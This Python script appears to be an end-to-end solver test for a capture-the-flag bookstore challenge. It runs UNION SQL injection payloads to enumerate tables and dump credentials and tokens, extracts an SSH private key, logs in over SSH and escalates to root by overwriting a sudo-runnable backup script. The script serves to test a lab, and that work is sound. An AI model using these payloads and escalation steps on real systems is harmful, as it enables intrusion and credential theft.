#!/usr/bin/env python3
"""Player-path E2E: UNION injection on book search -> internal token
-> staff migration credential -> staff login -> settlement code and
ops SSH private key -> SSH as bookstore -> sudo writable backup
script -> /root/root.txt. Only player-reachable HTTP/SSH; exact Flags
compared with Manifest values passed via environment (never printed)."""
import http.cookiejar, json, os, re, subprocess, tempfile, urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("TARGET_URL", "http://127.0.0.1:8080").rstrip("/")
WEB = os.environ["EXPECTED_WEB_FLAG"]
USER = os.environ.get("EXPECTED_USER_FLAG") or os.environ["EXPECTED_ADMIN_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
SSH_HOST = os.environ.get("SSH_HOST", "127.0.0.1")
SSH_PORT = os.environ.get("SSH_PORT", "2222")
FLAG_RE = re.compile(r"TTP\{[a-z2-7]{16}\}")

def opener():
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

def call(op, path, data=None):
    req = urllib.request.Request(BASE + path,
        data=json.dumps(data).encode() if data is not None else None,
        headers={"Content-Type": "application/json"},
        method="POST" if data is not None else "GET")
    try:
        with op.open(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def search(op, q):
    status, body = call(op, "/api/search?q=" + urllib.parse.quote(q))
    return status, json.loads(body)

op = opener()
print("[1/9] Column count via UNION SELECT NULL,...")
cols = None
for n in range(1, 10):
    status, _ = search(op, "' UNION SELECT " + ",".join(["NULL"] * n) + "--")
    if status == 200:
        cols = n; break
assert cols == 6, cols

print("[2/9] PostgreSQL type strictness: text in integer column fails")
status, body = search(op, "' UNION SELECT 'x',NULL,NULL,NULL,NULL,NULL--")
assert status == 500 and ("cannot be matched" in json.dumps(body)
    or "invalid input syntax for type integer" in json.dumps(body)), (status, body)

print("[3/9] Enumerate tables via information_schema")
status, body = search(op, "' UNION SELECT NULL,table_name,NULL,NULL,NULL,NULL "
                           "FROM information_schema.tables WHERE table_schema='public'--")
tables = {r["title"] for r in body["results"] if r.get("title")}
assert "internal_records" in tables and "staff_migration_accounts" in tables, tables

print("[4/9] Read internal procurement token (Web Flag)")
status, body = search(op, "' UNION SELECT NULL,title,body,NULL,NULL,NULL FROM internal_records--")
found = FLAG_RE.findall(json.dumps(body, ensure_ascii=False))
assert WEB in found, "web flag not retrieved via UNION"

print("[5/9] Read staff migration credential and log in as staff")
status, body = search(op, "' UNION SELECT NULL,username,temp_password,NULL,NULL,NULL "
                           "FROM staff_migration_accounts--")
rows = [r for r in body["results"]
        if str(r.get("author", "")).startswith("tmp-")]
assert rows, body
cred = rows[0]
status, body = call(op, "/api/login", {"username": cred["title"], "password": cred["author"]})
assert status == 200 and json.loads(body)["user"]["role"] == "staff", (status, body)

print("[6/9] Staff memo settlement code (User Flag) and ops SSH private key")
status, body = call(op, "/api/admin/overview")
assert status == 200
assert USER in FLAG_RE.findall(body), "user flag not retrieved"
notes_text = "\n".join(n.get("body", "") for n in json.loads(body)["notes"])
m = re.search(r"-----BEGIN OPENSSH PRIVATE KEY-----.*?-----END OPENSSH PRIVATE KEY-----",
              notes_text, re.S)
assert m, "ops private key not found in staff memo"
key_text = m.group(0) + "\n"

def ssh(key_path, command):
    return subprocess.run(
        ["ssh", "-i", key_path, "-p", SSH_PORT,
         "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
         "-o", "BatchMode=yes", "-o", "ConnectTimeout=10",
         f"bookstore@{SSH_HOST}", command],
        capture_output=True, text=True, timeout=30)

with tempfile.NamedTemporaryFile("w", suffix=".pem", delete=False) as fh:
    fh.write(key_text); key_path = fh.name
os.chmod(key_path, 0o600)
try:
    print("[7/9] SSH key login as bookstore, inspect sudo rights")
    r = ssh(key_path, "id; sudo -l")
    assert r.returncode == 0, r.stderr
    assert "bookstore" in r.stdout and "backup.sh" in r.stdout, r.stdout
    print("[8/9] Sudo misconfiguration: writable backup script runs as root")
    r = ssh(key_path,
            "printf '#!/bin/sh\\ncat /root/root.txt\\n' > /opt/bookstore/scripts/backup.sh"
            " && chmod +x /opt/bookstore/scripts/backup.sh"
            " && sudo /opt/bookstore/scripts/backup.sh")
    assert r.returncode == 0, r.stderr
    print("[9/9] Root Flag exact match")
    assert ROOT_FLAG in FLAG_RE.findall(r.stdout), "root flag not retrieved"
finally:
    os.unlink(key_path)
print("PASS: UNION probing, schema enumeration, Web/User Flags, SSH login, sudo privesc, Root Flag")
